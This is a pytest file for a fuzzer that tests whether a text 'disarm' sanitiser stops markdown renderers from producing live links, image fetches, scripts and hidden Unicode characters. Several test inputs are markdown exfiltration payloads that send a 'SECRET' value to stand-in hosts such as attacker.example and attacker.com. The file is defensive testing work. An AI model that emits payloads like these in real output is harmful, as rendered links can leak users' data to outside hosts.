"""Disarm-vs-renderer fuzzer, STRICT: no survivor is accepted, in any renderer (linkify ones included).

Bug B1 (py/airlock/disarm.py `defang`: a defanged URL, a protocol-relative `//host` and a bare `host.tld` were
re-linked by linkify renderers) was fixed at merge M2: the xfail(strict) marks and known_failing_disarm.txt are gone and
the 62 reproducers pass for real. What still fails is the over-removal class (visible text lost), kept as strict xfail.
"""
import json
from pathlib import Path

import pytest

from airlock.disarm import disarm_text
from eval.fuzz import disarm_fuzz, ratchet
from eval.fuzz.disarm_oracle import classify

HERE = Path(__file__).resolve().parents[1]
FOUND = HERE / "found" / "disarm"
# Over-removal that remains after the B1 fix: markdown-it prints a `data:` destination as literal text, disarm removes
# the whole link construct (fail-closed; the words survive only in the inert receipt side-part).
LOSS_KNOWN = {"lost-visible-b1b7bb77b65a.json", "lost-visible-d72b26a0bbf2.json"}
VECTORS = sorted(FOUND.glob("*.json"))


@pytest.fixture(scope="module")
def res():
    return disarm_fuzz.run(500, seed=5)


def test_renderers_installed(res):
    assert len(res["renderers"]) >= 4 and "mistune" in res["renderers"] and res["headless_browser"] is False


def test_classes_that_hold_today(res):
    """Pinned guarantees that must never regress: no Unicode tag/bidi/zero-width, no element other than <a>, no event
    handler, comment or CSS url() survives in ANY renderer (image, script, iframe, raw-HTML classes are clean)."""
    bad = [f for f in res["findings"] if f["kind"] == "survivor"
           and f["finding"] not in ("element <a>", "fetchable <a href>")]
    assert not bad, bad
    assert not [f for f in res["findings"] if any(k in f["finding"] for k in ("unicode tag", "bidi", "zero-width"))]


def test_no_survivor_in_any_renderer(res):
    assert not [f for f in res["findings"] if f["kind"] == "survivor"], res["findings"]


@pytest.mark.xfail(strict=True, reason="over-removal: malformed link/reference constructs lose visible words (low, fail-closed)")
def test_visible_text_preserved(res):
    assert not [f for f in res["findings"] if f["kind"] == "loss"], res["findings"]


def test_found_vectors_are_listed_and_pinned():
    assert len(VECTORS) >= 40 and ratchet.verify() == []
    assert LOSS_KNOWN <= {v.name for v in VECTORS}


@pytest.mark.parametrize("vec", [pytest.param(v, id=v.name, marks=[pytest.mark.xfail(strict=True, reason="over-removal of a data: link (low, fail-closed)")]
                                              if v.name in LOSS_KNOWN else []) for v in VECTORS])
def test_found_reproducer_is_clean(vec):
    d = json.loads(vec.read_text(encoding="utf-8"))
    problems = disarm_fuzz.check(d["input"], d["markers"], disarm_fuzz.renderers())
    assert not problems, problems


def test_oracle_can_fail_on_a_broken_disarm(monkeypatch):
    rends = disarm_fuzz.renderers()
    monkeypatch.setattr(disarm_fuzz, "disarm_text", lambda pid, t, **k: (t, (), []))
    bad = disarm_fuzz.check("![VIS0](https://attacker.example/c?d=S) <script>x</script>\U000E0041", ["VIS0"], rends)
    assert bad and any("fetchable" in p or "unicode tag" in p for ps in bad.values() for p in ps)


def test_oracle_accepts_clean_output():
    rends = disarm_fuzz.renderers()
    assert disarm_fuzz.check("plain VIS0 text and **bold**", ["VIS0"], rends) == {}


def test_oracle_flags_bare_domain_and_protocol_relative_in_linkify_renderers(monkeypatch):
    """The B1 class, asserted positively: the oracle sees the live link in the RAW text, and none after disarm."""
    rends = {k: v for k, v in disarm_fuzz.renderers().items() if "linkify" in k or "gfm" in k}
    assert rends
    for text in ("VIS0 attacker.com/c?d=SECRET", "<//attacker.com/c?d=SECRET> VIS0", "VIS0 https://attacker.com/c?d=S"):
        with monkeypatch.context() as m:   # raw text (no disarm): the renderers link it
            m.setattr(disarm_fuzz, "disarm_text", lambda pid, t, **k: (t, (), []))
            res = disarm_fuzz.check(text, ["VIS0"], rends)
        assert res and all(classify(p) == "survivor" for ps in res.values() for p in ps), text
        assert disarm_fuzz.check(text, ["VIS0"], rends) == {}, text   # through the real disarm: clean


def test_disarm_keeps_visible_text():
    out, _r, _x = disarm_text("p", "[VIS1](https://a.example/x) and ![VIS2](https://a.example/y)‮")
    assert "VIS1" in out and "VIS2" in out and "https://" not in out
